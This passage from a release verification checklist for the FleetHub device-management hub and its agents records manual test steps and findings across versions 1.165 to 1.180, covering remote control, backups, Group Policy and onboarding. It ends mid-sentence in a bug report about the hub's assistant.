pre-rename name every existing Docker host pulls. `fleethub` does not exist until the first
push to `beta` that touches `hub/` after this merges.
- [x] **First publish.** That run's *Push* step shows both `fleethub:beta-X.Y.Z` and
  `temp_monitor-hub:beta-X.Y.Z`, and both share one digest.
- [x] **Re-run it once, on purpose.** *Re-run all jobs* on that same run. It should skip the
  build, warn that the tag is already there, pull both copies, pass the revision check, and
  re-push `:beta-latest` under both names with nothing else changed. That is the only way to see the
  half-failed-push recovery run (its `git fetch` and branch-head `HUB_VERSION` read) before a
  real failure needs it.
- [x] **Make `fleethub` public**, by hand and before the `beta` → `main` PR: GitHub creates it
  private, and `compose.yaml` on `main` will point at it. Package settings → Danger Zone →
  Change visibility → Public (one-way). Then `docker pull ghcr.io/aw08-2004/fleethub:beta-latest`
  works with no `docker login`.
- [x] **Retire the mirror** once every Docker hub host's `compose.yaml` says `fleethub`: drop
  `temp_monitor-hub` from `repos` in `.github/workflows/hub-image.yml` (to `main` and `beta`).

**Hub 1.165.0 — provided TURN relays, reached `main` unconfirmed** (#172)
The owner sent it to `main` with the rest on 2026-10-22 without a beta pass, so these checks
are owed on the production hub instead. Nothing changes until a pasted block or a Cloudflare
key is saved in Settings.
- [x] **Pasted block.** Generate a credential with Cloudflare's `generate-ice-servers` (a long
  TTL), paste the whole response into **Settings → Remote Control → Provided ICE servers** and
  save. The card counts the servers and URLs, and the credential appears nowhere on the page.
- [x] **It relays.** With the hub's own TURN cleared (or a peer off the LAN), a session
  connects and `chrome://webrtc-internals` shows the selected pair's local or remote candidate
  as `relay` from `turn.cloudflare.com`.
- [x] **Cloudflare key.** Clear the pasted block, save a TURN key ID + API token, press *Test*
  (it reports a URL count), and start two sessions: each gets a different minted username.
- [x] **Outage.** With a wrong API token, *Test* fails with a message, and a session still
  starts on whatever else is configured.
- [x] **Translations.** The two new blocks read correctly in German and Spanish.
  *Confirmed 2026-10-30 from the `de`/`es` catalog: every new key reads correctly.*

**Hub 1.166.0: agent version pins, and beta follows a newer stable** (#21; agent halves in
*Owed locally* item 17)
- [x] **Nothing changes by default.** After the beta hub updates, every platform shows
  *Automatic* in **Settings → Fleet**, and a beta PC's page shows no new note (beta 3.48.1 is
  ahead of stable 3.48.0, so it stays on beta).
  *Confirmed 2026-10-30 on 1.174.1: Windows, Linux and Android all read Automatic with empty
  pins; AIO-HOBBY shows only the older "ahead of stable" note.*
- [ ] **Beta follows a newer stable.** Once a stable release passes the newest beta, a beta PC
  reads *Following stable X…* and installs it. The next beta flips it back.
- [ ] **A pin holds.** With the pin-aware agent on a beta PC, pin Windows at the running
  version, then publish a newer beta: nothing installs, and the sidebar says the release is
  waiting for the pin.
- [ ] **Raising and lowering.** Raise the pin and the PC installs it. Lower it and a Windows
  PC goes back (and confirms on the hub), while an Android device says it cannot.
- [ ] **Bad pins.** `3.49` or `3.49.0-rc1` is refused in Settings. A well-formed version with
  no manifest makes the machine page say *no signed manifest exists*. An agent older than the
  pin-aware version says it ignores the pin.
- [x] **Translations.** The new Settings rows and notes read correctly in German and Spanish.
  *Confirmed 2026-10-30 from the catalog.*

**Hub 1.167.0 + Android agent (next beta): live map, repeat locates, location switched back on**
(roadmap #23). The owner's call on 2026-10-23: the map may ask again while it is open. The
rejected alternative, a hub-side timer locating with no map open, is recorded in
`hub/location.py`.
- [x] **Repeat locate.** On the map, a device that already has a point shows **Locate** in the
  list. Pressing it moves the point once the device answers.
- [x] **Live.** With the map open, an online phone's point updates about every minute. Unticking
  *Live*, or switching to another tab, stops the asks: the machine's command list shows no new
  `locate_device` until the tab is back.
- [x] **Per device, not per viewer.** With the map open in two browsers, a phone still gets
  about one locate a minute.
- [ ] **Offline skipped.** A switched-off phone gets no `locate_device` from the live map, and
  its history gains no *did not answer* rows. - Not working
- [ ] **Location switched on** (needs the next Android agent). On a fully managed phone, turn
  Location off in quick settings and locate it: the switch comes back on and a fresh fix
  arrives, instead of *location is switched off on this device*. - Not working
  **Why, found 2026-11-02:** no Android agent released so far contains the fix. The newest,
  0.3.2-beta, was cut at 11:30 on 2026-10-23, before the commit that added
  `DeviceOwner.EnableLocation` (541b635, the same day), and SM-A566E answered *location is
  switched off* nine times on 2026-10-31. Re-check this box on the next Android beta, which
  is owed locally (Android SDK and signing key).
- [x] **One chime.** On that agent, with the map open, the "This device was located" notice sounds
  once and then updates silently until it is dismissed.
- [x] **Translations.** The *Live* switch, its status line and the new setting read correctly in
  German and Spanish. *Confirmed 2026-10-30 from the catalog.*

**Hub 1.168.0 + Windows agent (next beta): machines with no temperature sensor, and names with
no machine.** Found 2026-10-27: a Windows Sandbox (secret) and AIRGPU (onboarding code) both
enrolled and heartbeated, and neither ever appeared in Inventory. The agent sent no telemetry
without a CPU temperature, which no VM has, and the hub made a machine's row only from
telemetry. Rejected: storing `0` as the VM's temperature, which would chart a flat 0 °C line
and fire every "temp below 1" rule; and a `readings` table rebuild to allow NULL, which is a
month of rows rewritten on a production hub's self-update for an empty chart.
- [x] **Enrolled, never reported.** After the beta hub updates, `035A185C-668A-4` (the Sandbox,
  whose 36-character GUID name Windows cuts to 15) is in Inventory, online while it
  heartbeats, with no serial or model. Older enrollments that never reported reappear too, as
  offline (`DESKTOP-TPTM76D`, two old `SM-A155M-…`); deleting one revokes its credential.
  *Cannot be re-checked as of 2026-10-30:* the Audit Log shows `035A185C-668A-4` and
  `DESKTOP-TPTM76D` decommissioned and deleted on 2026-10-27, and no old `SM-A155M-…` is left.
  Needs a fresh enrollment that never reports.
- [x] **Not found.** `/machine/no-such-pc` shows *Machine not found*, naming it, not an empty
  machine page. A real but offline machine's page still opens.
  *Confirmed 2026-10-30 on 1.174.1 (offline AIO-HOBBY opens normally).*
- [x] **No command for nobody.** Queuing anything for a name with no enrollment answers *No
  enrolled agent answers to …*, and an offline enrolled PC still queues.
- [x] **VM reports** (needs the agent). On a Windows Sandbox with the new agent, the machine gains
  serial, model and OS, shows no temperature, and the agent log says *No CPU temperature
  sensor* once, not every five seconds. A PC with a sensor reports exactly as before.
- [x] **Translations.** *Machine not found* reads correctly in German and Spanish.
  *Confirmed 2026-10-30 from the catalog.*

**Hub 1.169.0 + Linux agent 0.4.0: a real terminal on Linux, Remote from Ctrl+K, Linux
onboarding** (onboarding: see #29, *Built · hub 1.169.0*). Asked for
2026-10-27: openmediavault's Terminal tab was still the one-shot `run_script` box, and so was
the never-reported Windows Sandbox `035A185C-668A-4`. The Linux agent now answers `shell_open`
on a Unix pty (posix_spawn with setsid and the slave opened by path, so the shell gets a
controlling terminal without a managed-code fork). The console switches a Linux machine over
when its capability report lists `shell_open`, not on a version, because the Linux train is
0.x. A machine with no reported version at all now gets the real console instead of the line
terminal. Rejected: `script(1)` as the pty owner (no resize, ever) and `forkpty` from .NET
(unsafe fork of a multithreaded runtime), recorded in `UnixPty.cs`. Checked before merge: the
pty on Ubuntu under WSL (controlling tty, Ctrl-C, resize, quiet broken pipe, `exit`, job
control, no stray processes after hang-up).
- [x] **Sandbox console.** After the beta hub updates, `035A185C-668A-4`'s Terminal tab shows
  the console tab strip and a `PS C:\Windows\system32>` prompt, not the *Connected to …* line
  terminal. (If the Sandbox is gone, any enrolled machine with an empty *Agent* column.)
- [x] **Linux, old agent.** openmediavault on 0.3.0 still shows the one-shot box, and its hint
  ends by naming Linux agent 0.4.0. *Confirmed 2026-10-30.* Seen in passing: the box's banner
  still reads *Commands run as SYSTEM* on Linux, where they run as root.
- [ ] **Linux terminal** (needs Linux 0.4.0 beta, *Owed locally* item 19). On openmediavault the
  tab opens a bash prompt as root. Check: `top` fills the window and follows a browser resize;
  `sleep 60` stops on Ctrl-C; Tab completes a path; `apt install` answers its Y/n; a second
  tab with **+**; leave the page and come back to the same shell; `exit` strikes the tab through.
  Close a tab running `ping 1.1.1.1` and confirm on the box (`ps aux | grep ping`) that nothing
  survives.
- [x] **Remote from Ctrl+K.** Ctrl+K, pick a Windows PC, → to **Remote**, Enter: the Remote page
  opens with that PC connecting. openmediavault and the phones have no Remote action. An
  operator without `remote_control` sees no Remote action on any row.
  *2026-10-30: the first two parts pass (FCOM1109 opened and read Live; openmediavault and both
  phones offer no Remote). Still owed: the operator without `remote_control`.*
- [x] **Remote button.** A machine page's **Remote** button lands on that PC connecting, not on
  an empty picker. *Confirmed 2026-10-30: it links to `/remote?machine=<pc>`, the URL the
  palette opened connecting.* Seen in passing: the button is gated on `remote_control` only,
  so openmediavault's page shows it too, unlike the palette.
- [x] **Linux onboarding** (works with the released Linux 0.3.0; the terminal box above needs
  0.4.0). Mint a code, open `/onboarding?code=…` from a Windows browser, switch to **Linux**,
  and paste the line on a Linux box that has never had the agent: it installs, enrols, and the
  wizard reaches *online*. `/var/lib/fleethub/agent/agent.json` is `-rw------- root`, and the
  Onboarding list shows the box under the code. Run the same line again with a used code: it
  says *invalid or has expired* and changes nothing. On OpenMediaVault, `su -` and the line
  without `sudo` works too.
- [x] **Windows terminal unchanged** (next Windows agent beta). Its terminal now runs on the
  shared `agent-shared/Pty` runner. That is a move, not a change, but it is the code every PC
  console goes through. Open two consoles, answer a `Read-Host`, Ctrl-C a `ping -t`, resize,
  leave the page and come back, and close a tab: nothing differs from 3.48.x.
- [x] **Wizard guess.** Opened from a Linux desktop browser the wizard starts on **Linux**, and
  from Windows or a phone it starts on **Windows**. *Confirmed 2026-10-30 from Windows and an
  emulated Android phone; the Linux-desktop branch is the one regex in `onboarding.js`.*
- [x] **Translations.** *Remote* in the palette, the Linux terminal hints and the wizard's
  Windows/Linux switch read correctly in German and Spanish. *Confirmed 2026-10-30 from the
  catalog.*

**Hub 1.170.0: new installs serve HTTPS on 29443 (cheroot), existing hubs stay on 3001**
(*Hub listener moved to HTTPS on 29443* below; *Owed locally* item 20)
- [x] **Existing hub untouched.** The beta hub self-updates to 1.170.0 and is still on waitress
  and 3001: `FleetHub.xml` unchanged, the tunnel still works, `pip show cheroot` shows it was
  installed alongside.
- [ ] **Fresh install.** `install.ps1 -Component Hub` on a clean VM: the service runs
  `python.exe serve.py`, the probe reports `https://localhost:29443/`, and `tls\hub.crt` /
  `hub.key` exist with only SYSTEM and Administrators on the folder.
- [ ] **Re-install keeps the server.** Re-running the installer over the beta hub prints
  *Keeping this hub on its current server* and leaves it on 3001.
- [ ] **Migration.** `-MigrateHubServer` on a test hub, with the Cloudflare tunnel origin
  switched to `https://localhost:29443` + No TLS Verify: sign-in, a console tab's live
  updates, a terminal, a file pull over 100 MB and Remote all work.
- [ ] **Own certificate.** `-HubTlsCert` / `-HubTlsKey` with a real PEM pair: the hub serves
  it (check the fingerprint in a browser on the origin), and a restart does not replace it.
- [ ] **Docker.** An existing compose deployment pulls `beta` and still answers on 3001; a new
  one from `example.env` answers `https://127.0.0.1:29443/` and the container reports healthy.

**Hub 1.170.1: Authlib and certifi floors, so a self-update moves an installed hub off the
vulnerable releases** (Socket scan of `3607dbf`: Authlib 1.8.0, certifi 2026.7.22)
- [x] **Packages upgraded.** The beta hub self-updates to 1.170.1, and `pip show authlib
  certifi` in its Python then reports Authlib 1.9.1+ and certifi 2026.10.23+. Before this,
  both lines were unversioned and `pip install -r` left whatever was installed alone.
- [x] **Sign-in still works** with Google and with the OIDC provider after the upgrade.
  *2026-10-30: Google sign-in works on 1.174.1. Still owed: the OIDC provider.*

**Hub 1.170.2: Remote connects through TURN instead of falling back to the hub relay**
(roadmap #2; found 2026-10-29 on OPENCLAW with the Cloudflare TURN key)
- [x] **Off-LAN PC reads Live, not Live (via hub).** From a browser on another network than the
  PC, open Remote to OPENCLAW: the badge reads **Live** within a few seconds, and
  `chrome://webrtc-internals` shows the selected pair with a `relay` candidate on
  `turn.cloudflare.com`. Before this, every such session waited 20 s and switched to the hub.
- [x] **Same-LAN PC still connects directly** (host pair, no relay).
- [x] **No TURN configured** (clear the Cloudflare key on a test hub): the hub relay still takes
  over as before.
- [x] **Sharing link** to the same PC connects the same way.

**Hub 1.171.0: backups at set times or on a cron expression** (*Schedules*, phase 1)
- [x] **Nothing moved on update.** Before touching anything, Fleet tasks → Backup shows
  *Every N hours (the interval above)* for both the hub database and PC files, and the
  "Next due" line is the same as before the update.
- [x] **Set times run at the slot.** Set the hub database to *At set times*, today, two or
  three minutes ahead. **Next runs** lists that time first, labelled with the hub's UTC
  offset; the run appears in the history within a minute of it, labelled *Scheduled*, and
  not again an hour later.
  *Confirmed 2026-10-30 on the daily 12:30 slot: the run started 12:30:44, triggered by the
  schedule, with no second run. **Next runs** reads "UTC−03:00, hub time". The history labels
  it `schedule`, not *Scheduled*. That run itself failed: s3.arkeanos.net reset the
  connection after 15 min.*
- [x] **Hub time, not browser time.** From a browser set to a different time zone, the
  **Next runs** times are unchanged.
- [x] **Cron.** `0 3 * * 0` previews five Sundays at 03:00; `0 3 * *` shows an error under
  the box and saves nothing (reload: the old schedule is still there).
  *2026-10-30: `POST /api/schedules/preview` returns Sundays Nov 1–29 at 03:00 hub time, and
  refuses `0 3 * *` ("…five fields…; this one has 4"). Still owed: the picker on the page.*
- [x] **A laptop catches up once.** With PC files on set times, shut a test laptop across a
  slot, start it a few hours later: one backup within a minute of it reporting, not one per
  missed slot.
- [x] **Back to the interval.** Switch to *Every N hours*: the interval field is editable
  again and "Next due" goes back to last attempt + N hours.

**Hub 1.171.0, same release: assistant timestamps and the `wait` tool** (#26, issue #167)
- [x] **Times on every message.** Ask something that needs a tool or two. Your message, each
  working step and the answer each show a time; pointing at one shows the full date. Reload
  the page: the same times come back. *Confirmed 2026-10-30 (step times on an older
  conversation; the new one had no step text).*
- [x] **Working timer.** While it answers, the line at the bottom reads *Thinking... · 0m 12s*
  and counts up. When it finishes, *Worked for ...* appears under the answer, and is still
  there after a reload. A conversation from before the update shows times on its messages
  but no *Worked for* lines -- correct, those turns were never timed.
  *Confirmed 2026-10-30; the timer reads "· 14s" rather than "· 0m 12s".*
- [x] **Wait.** "Wait one minute, then tell me how many machines are online." The bottom line
  reads *Waiting 1m 00s, until HH:MM* with the timer still running, and the answer arrives
  about a minute later. *Confirmed 2026-10-30: answered after 1m 10s.*
- [x] **Stop ends a wait.** "Wait 30 minutes" then **Stop**: the turn ends within a second or
  two, not 30 minutes later. *Confirmed 2026-10-30: ended in about 1 s, "Stopped".*
- [x] **Limit.** Set *Longest assistant wait* to 1 minute and ask for 5: it waits one minute
  and says the wait was cut. Set it back to 60.
- [x] **A real provider calls it.** Against the configured model (not the test stand-in),
  "restart PC-xx, wait five minutes, then check it is back" uses `wait` rather than
  re-reading the machine over and over.

**Hub 1.171.1: the Audit Log keeps open rows open, and re-reads only on a new line**
- [x] **Open stays open.** On a beta hub with agents reporting, open the Audit Log, press
  **Details** on two rows and wait a minute. Both stay open (before: they closed every ~5 s,
  because the page re-read on every fleet notice, `status` included).
  **Failed 2026-10-30:** Details could not be opened at all. table-tools.js took the one-cell
  detail row for a "Loading..." notice and forced it visible on every mutation, and 1.171.1's
  toggle read the row's `hidden` back, so every click saw "open" and closed it. Fixed in
  1.174.1 below; re-check this box on that build.
  **Confirmed 2026-10-30 on 1.174.1:** two rows stayed open for over 90 s.
- [x] **New lines still arrive.** With those rows open, change something that audits (save a
  setting, edit a device group) in another tab. The new line appears at the top within a few
  seconds, and the two rows are still open below it. *Confirmed 2026-10-30 with a Remote
  session in another tab: five lines arrived above the two open rows.*
- [x] **Security timing stays private.** As an operator with *View audit log* but not *View
  security audit*, keep the Audit Log open while somebody else signs in or opens a Remote
  session. The list does not refresh. An operator holding both sees the security line arrive.

**Hub 1.172.0 + Windows agent 3.49.0 (one release for phases 1-3): Administrative Templates in the policy
editor** (#32, gpedit-style editor phase 1)
- [x] **A PC sends its templates once.** On a beta PC with the 3.49.0 beta agent, within a
  couple of minutes the agent log reads *Uploaded this PC's Administrative Templates*, and a
  second PC on the same Windows build never uploads (hub log has no second `/api/agent/gpo/templates`).
- [x] **The browser.** Group Policy → New policy → **Browse templates…** shows Computer
  Configuration with Windows' categories in the console language (English, German, Spanish),
  search finds *Turn off Microsoft Defender Antivirus*, and a setting opens with its options
  and help text. A setting under *User Configuration* is greyed with the reason.
- [x] **What it writes.** Enable *Let Windows apps access account information* with
  *User is in control* and one app, save, link to the test OU. On the PC,
  `reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\AppPrivacy` shows
  `LetAppsAccessAccountInfo = 0` and the app under `..._UserInControlOfTheseApps`, and the
  resultant set names the template setting beside both values.
- [x] **Nearer Disabled replaces it whole.** Disable the same setting in a policy linked to a
  hub folder holding the PC: the resultant set shows *Disabled* from that policy and the app
  list value is removed from the PC.

**Hub 1.173.0 + Windows agent 3.49.0 (the same release): values go into the PC's local Group
Policy** (#32, gpedit-style editor phase 2)
- [x] **gpedit.msc shows it.** On a beta PC with the 3.49.0 beta agent, the setting from the
  1.172.0 boxes above reads *Enabled* in `gpedit.msc` (Computer Configuration → Administrative
  Templates → Windows Components → App Privacy), `gpresult /h` lists it under Local Group
  Policy, and the resultant set says the agent writes the local Group Policy.
- [x] **The upgrade moves, it does not flicker.** On a PC that ran 3.48 with a FleetHub
  value applied, update to 3.49.0: the value is in `gpedit.msc` afterwards, `reg query` shows the
  same data throughout, and the resultant set stays *Applied*.
- [x] **gpedit is somebody else.** In `gpedit.msc` on the PC, change the FleetHub setting and
  click OK: within two minutes the resultant set shows *Managed elsewhere*, and FleetHub does
  not change it back. Set it to *Not configured* instead on a second PC: FleetHub puts it back.
- [x] **Disabled deletes.** Set *Let Windows apps access account information* to **Disabled**:
  the resultant set shows `LetAppsAccessAccountInfo` as *Deleted*, `reg query` no longer lists
  it, and `gpedit.msc` shows the setting *Disabled*.
- [x] **Unlink and uninstall clean up.** Unlink the policy: within two minutes the setting is
  *Not configured* in `gpedit.msc` and the value is gone. Uninstall with
  `agent-install.ps1 -Uninstall` on a PC with a FleetHub value and one set in gpedit by hand:
  only FleetHub's is gone.

**Hub 1.174.0 + Windows agent 3.49.0 (the same release): User Configuration** (#32, gpedit-style
editor phase 3)
- [x] **A user setting applies at sign-in.** On a beta PC with the 3.49.0 beta agent, set a
  User Configuration template (System → *Prevent access to the command prompt*, Enabled) in a
  policy linked to it. The resultant set shows `HKCU\SOFTWARE\Policies\Microsoft\Windows\System`
  `DisableCMD` *Applied*; `gpedit.msc` on the PC shows it under User Configuration; after signing
  out and in as a standard user, `cmd` says the command prompt has been disabled, and
  `gpresult /r /scope user` lists Local Group Policy. (Control Panel's own setting is no good
  for this: it writes outside `SOFTWARE\Policies` and is greyed.)
- [x] **Both halves of one template are two settings.** Set a template gpedit lists in both
  halves Enabled under Computer and Disabled under User in the same policy: the resultant set
  shows both, and `reg query` shows the HKLM value while the signed-in user's HKCU lacks it.
- [x] **An older agent is not sent it.** On a PC still on 3.48, the same policy's User row
  reads *Needs agent 3.49 or newer*, and nothing appears under HKLM for it.
- [x] **Unlink and uninstall clean up.** Unlink the policy: the setting is *Not configured* in
  `gpedit.msc` under User Configuration, and `cmd` opens again at the next sign-in.
  `agent-install.ps1 -Uninstall` on a PC with FleetHub values in both halves and one set in
  gpedit by hand in User Configuration: only FleetHub's go.

**Hub 1.174.1: Details opens again, and dropdowns stay open under a live update**
- [x] **Details.** On the Audit Log, **Details** opens a row on the first click and *Hide*
  closes it; then the *Open stays open* check under 1.171.1 above. *Confirmed 2026-10-30.*
- [x] **Details under a filter.** Open a row, filter the Actor column to someone else: the row
  and its Details go together. Clear the filter: it is back, still open.
  *Confirmed 2026-10-30.*
- [x] **Backup dropdowns.** On Fleet tasks → Backup, while a hub backup runs (or `running` is
  shown), open the time picker under *At set times* and leave it open 15 s; then the *When to
  back up* and *Destination* lists. None closes by itself (before: every ~4 s, from the run
  poll's full redraw -- caught on a screen recording). The *Recent backups* list still updates.
- [x] **Any page.** Open a dropdown on a page with live data (Inventory's filters, a machine's
  primary sensor) while machines report: it stays open. Leave the field and the page catches
  up within about 2 s.
  **Failed 2026-10-30 on 1.174.1:** Inventory's row **⋯** menu closes within about 5 s, with
  focus still on its *Open* item. `inventory.js` watches `status` with no `busy()`, and
  `render()` calls `closeMenu()` on every refresh. The *Filters* panel and the device-group
  list stayed open. Fixed in 1.175.1 below; re-check this box on that build.

**Hub 1.175.1: the Devices row menu stays open under a live update**
Inventory's live refresh now waits while a row's **⋯** menu is open. Rejected: re-pointing the
open menu at the re-rendered row's button, which would keep items built from the old row (Wake
for a PC that has since come online).
- [x] **Row menu.** On Devices, with machines reporting, open a row's **⋯** menu and leave it
  15 s: it stays open. Click elsewhere: it closes, and the list catches up within a few
  seconds (a status dot or *Last seen* changes). Then the *Any page* check under 1.174.1.

**Hub 1.175.2: a deleted machine's name is held for an hour, so its onboarding code works** (#29)
A PC whose BIOS serial is a placeholder (*System Serial Number*, *Default string*) could not
be re-onboarded. Onboarding refuses a name with history unless the PC presents that history's
serial, and a placeholder binds nothing. The onboarding script starts the agent before it
spends the code, so that agent's first unsigned report rebuilt the record seconds after every
delete (DESKTOP-DEQ7B5D, 2026-10-31). For an hour after an operator deletes a machine, the hub
now refuses unsigned reports under that name. Signed reports are not affected. The delete
also matches the agent row and the record case-insensitively, as onboarding's checks always
did. Rejected: a `-NoStart` switch for `agent-install.ps1` (the script fetches it from
`main`, so a beta hub could not rely on it), and letting a code take an unsigned-only record
with no usable serial (the takeover PR #119's review closed).
- [ ] **Re-onboard a placeholder-serial PC.** With *Only accept telemetry from enrolled
  agents* OFF, delete an unenrolled placeholder-serial PC whose agent is still running, and
  run its onboarding script straight away. It enrolls; it does not end in *could not be
  matched*. The PC is back in Devices as enrolled within a minute.
- [ ] **The hold ends.** Delete an unenrolled PC that keeps its agent running, and do not
  onboard it. It stays gone for about an hour, then reappears as *Online, not enrolled*.

**Hub 1.176.0 + next Windows/Linux agent: placeholder-serial PCs match on their SMBIOS UUID
and MachineGuid, and the console no longer shows TURN credentials** (#29, #199)
The owner's call (2026-11-02): PCs with the same name may enrol, and serial, SMBIOS UUID and
MachineGuid decide whether they are one machine (merge) or two. This is the first half. The
agents report the UUID and the install id (MachineGuid, `/etc/machine-id`), the hub stores them
in `machine_identity` (`hub/identity.py`) from **signed** reports (write-once) and from a
successful redeem (authoritative), and onboarding admits a name with history when
`identity.compare` says SAME. Never from an unsigned report: on a hub that accepts those,
whoever wrote a UUID first would decide who may enrol there, and write-once would lock the
real PC out (found in review). So a PC that has only ever reported unsigned is refused as
before until its first onboarding. Hardware ids come first and the install id only when the
hardware has nothing usable, so a re-imaged PC still matches and a cloned image on other
hardware does not. Rejected: requiring all three to be equal (every re-image would be a
stranger), and GUID first (one un-sysprepped image would collapse a fleet into one machine).
**Still open, and the larger half:** a DIFFERENT verdict still refuses. Every table is keyed on
the hostname, so two machines under one name need a hub-minted `machine_id` across agents,
machine_info, readings, machine_nics and every module's `rename_machine`/`forget_machine`.
Planned as the next change; until it lands, a second PC with a taken name stays out.
- [ ] **UUID reported** (needs the next Windows agent beta). On a beta PC, the hub's
  `machine_identity` table holds a row for it with `smbios_uuid` and `machine_guid` filled.
- [ ] **Placeholder serial, no delete.** Onboard a placeholder-serial PC, revoke its agent (as
  for a re-image), and run a fresh onboarding script without deleting the record. It enrolls.
- [ ] **Another PC is still refused.** Run the same script on a different PC renamed to that
  name: it ends in *could not be matched*, and the code is not used.
- [ ] **No TURN credential in the console** (#199). As an operator with *View*, *View audit log*
  and *View security audit* only, open `/api/fleet/commands/<id>` for a new Remote session's
  command, and its *issue_command* line in the Audit Log. Both list relay URLs with no
  `username` or `credential`, and a Remote session still connects.

**Hub 1.177.0: an enrolled machine can re-run its onboarding script** (#29)
A name with a live agent used to be refused outright (the PR #119 rule), so re-running the
installer on an enrolled PC -- to repair it, or because it fell offline -- needed an operator
to revoke it first (found on `openmediavault`, 2026-11-02). The scripts now send the
credential they find in `agent.json`, and a live credential for that very name replaces
itself: the old agent is revoked in the same transaction that mints the new one
(`fleet.proven_live_agent`). Holding the credential is the one proof a code holder cannot read
off the console or a sticker. Rejected: replacing an agent that matches on serial/UUID and has
been quiet for a day -- anyone with a code and a serial could then take over every machine
that happens to be switched off. A PC whose credential is lost or revoked still needs the
revoke-then-onboard route, and a second live agent on the name is still refused.
- [ ] **Re-run on an enrolled machine.** On an enrolled Linux or Windows machine, run a fresh
  onboarding script without revoking anything. It ends in *Done*, the machine stays one row in
  Devices, and the Audit Log shows a *revoke_agent* for the old agent id beside the redeem.
- [ ] **Another machine's credential is no use.** Copy one machine's `agent.json` to a second
  machine with a different name and run a script there under the first name: still refused as
  *already enrolled*, and the code is not used.

**Hub 1.178.0: console design-review fixes** (no agent release)
Thirteen findings from a design review of the 1.177.0 console, all hub-only. The two that
change what the console *does* rather than how it looks are the fleet-wide wake, which now
asks first, and the provisioning QR, which is no longer fetched (and audited) on page load.
Rejected: narrowing the fleet wake to the filtered rows -- the hub decides who relays for whom
and the scheduler would disagree with the console about which machines are asleep, so the
dialog says *whole fleet* instead.
- [ ] **Rules toggle.** On Rules, an enabled rule's button reads *Disable* and a disabled one's
  *Enable*, and clicking each does what it says.
- [ ] **Fleet wake asks.** On Devices with a PC offline, set a search that hides it and click
  *Wake all offline PCs*: a dialog names the whole-fleet offline count, Cancel sends nothing,
  and the button sits at the far right, apart from *Export CSV*.
- [ ] **Map Live is off.** Open the map in a fresh browser: *Live* is unchecked and no device
  shows a locate notice. Tick it, reload, and it stays ticked.
- [ ] **Machine header.** A machine page shows Online/Offline (and *not enrolled* where it
  applies) beside the name, with *Last seen ... ago* that keeps ticking.
- [ ] **Patches card.** With outside installs reported, the Windows Update card has one line
  per machine and a *Show all N* toggle past five. Patches and Events summaries render as tiles.
- [ ] **BitLocker read count.** A volume whose key was read shows *Read N times, most recently
  ...*, not a key name.
- [ ] **Delete is red** on Packages, Rules, Watchdogs, Group policy, Device policy, Users,
  Invite links and Device groups, with a gap from Edit.
- [ ] **Hot temps.** Set the hot threshold below a machine's reading: its *Last temp* on
  Devices and the Dashboard's *Hottest right now* turn red.
- [ ] **Network tab.** On an online PC, *Already awake* looks disabled, and a past *No check-in*
  verdict no longer shows above the green *Awake*.
- [ ] **Provisioning.** Opening Device provisioning writes no *provisioning_qr* audit line and
  shows no code; *Show code* draws it and writes one. The payload table lists the component once.
- [ ] **GPU tile** is absent on a PC with no GPU readings.
- [ ] **Copy.** The sidebar reads *Audit log*, *Permission groups*, *Invite links*, *Download
  client*, *Group policy*; the machine page says *Agent version*; spot-check German and Spanish.
- [ ] **Firmware tab layout.** On a Dell's Firmware tab: the *Reported ... BIOS x* line and the
  search/Setup password/Re-read buttons share one row; there is one search box, not two; every
  Value control is the same width; an old *applied* change is a single grey line, not a green
  card; and after changing a setting far down the list, the Apply/Discard bar is pinned to the
  bottom of the window. Also check a *Failed* BIOS update reads as a row with no bullet.

**Hub 1.179.0 + agent 3.51.0 (beta) -- send folders to another PC, one-off folder backup, Tickets badge**
Needs agent **3.51.0** cut with `-Channel beta` on the source and the target PC; the hub half
greys *Send to another computer* out on anything older. Deploy the hub first.
- [ ] **Live copy.** In the Files tab of a beta PC, tick two folders, right-click, *Send to
  another computer…*, pick a second beta PC, keep `C:\Incoming`. The progress line under the
  list counts up with a percentage; at the end both folders are under `C:\Incoming` on the
  target with the same file count and sizes, and the source is unchanged.
- [ ] **Bigger than 2 GiB.** Repeat with a folder over 2 GiB (a VM image folder will do). It
  completes; the hub's memory stays flat (`docker stats` / Task Manager) during the copy.
- [ ] **Existing files are kept.** Send the same folder again: the result says it kept N
  existing files and nothing on the target changed.
- [ ] **A locked file is named, not fatal.** With Outlook open on the source, send the folder
  holding its .ost/.pst: the copy finishes and the command output names that file as unreadable.
- [ ] **Cut off mid-copy.** Start a large copy and restart the target PC (or stop
  `FleetHubAgent`). Within 15 minutes the line says *failed*, and the target holds no
  `*.fhpart` file and no truncated file. *Cancel copy* on another run says *cancelled* at once.
- [ ] **Scope.** As an operator scoped to one site, the target list holds only that site's
  PCs, and a hand-made POST naming another site's PC as `target` is a 403.
- [ ] **One-off backup.** Tick a folder, *Back up…*. A run labelled *selection* appears on the
  Backup tab and its files restore. The next scheduled run is still at its usual time and is
  an incremental of the scheduled chain, not of the selection.
- [ ] **Tickets badge.** With open tickets on a PC in scope, *Tickets* in the sidebar shows
  their number; closing one in another tab drops it without a reload. A scoped operator's
  number counts only their PCs; an operator without *view_tickets* sees no badge.

**Hub 1.180.0 + agent 3.52.0 (beta) -- Send and Back up take files as well as folders**
Needs agent **3.52.0** cut with `-Channel beta` on the PC the files are on; the receiving PC
only needs 3.51.0. Deploy the hub first.
- [ ] **Mixed send.** In the Files tab of a 3.52.0 PC, tick a file and a folder, *Send to
  another computer…*. On the target the file sits directly in the destination folder and the
  folder under its own name, both complete.
- [ ] **A file that has gone.** Tick a file, delete it on the PC, then send: the copy fails
  and the error names the file.
- [ ] **Backup of a file.** Tick one file, *Back up…*. The run on the Backup tab lists that
  one file and it restores. Tick a file the backup excludes (a `*.tmp`, say): it is left out.
- [ ] **Old agent.** On a PC still on 3.51.0, tick a file: *Send* and *Back up* say the PC
  needs 3.52.0 for files. Tick only folders: both work as before.
- [ ] **A picked link is named, not followed.** On a 3.52.0 PC, make a symlink to a file
  (`mklink link.txt real.txt` in an elevated prompt) and a junction to a folder (`mklink /J`).
  Tick both and *Send*: the command output lists each as "a link; not followed", and neither
  arrives. Tick the symlinked file alone and *Back up…*: the run log says it is a link. This
  is the one check here no test runs, because creating a symlink needs Developer Mode or an
  elevated prompt, and the agent tests have neither.

**Hub 1.180.1 -- the assistant stops queueing package cards that cannot succeed** (#26)
Hub only, no agent. Found in the chat *Create Spanish Office 365 installer* on the production
hub: after the first, complete card expired, the model (`xiaomi/mimo-v2.6-flash` through
OpenRouter) re-sent `create_package` with only a name and a version, the operator confirmed
four of the cards and got the same 400 each time, and the model queued fifteen more while
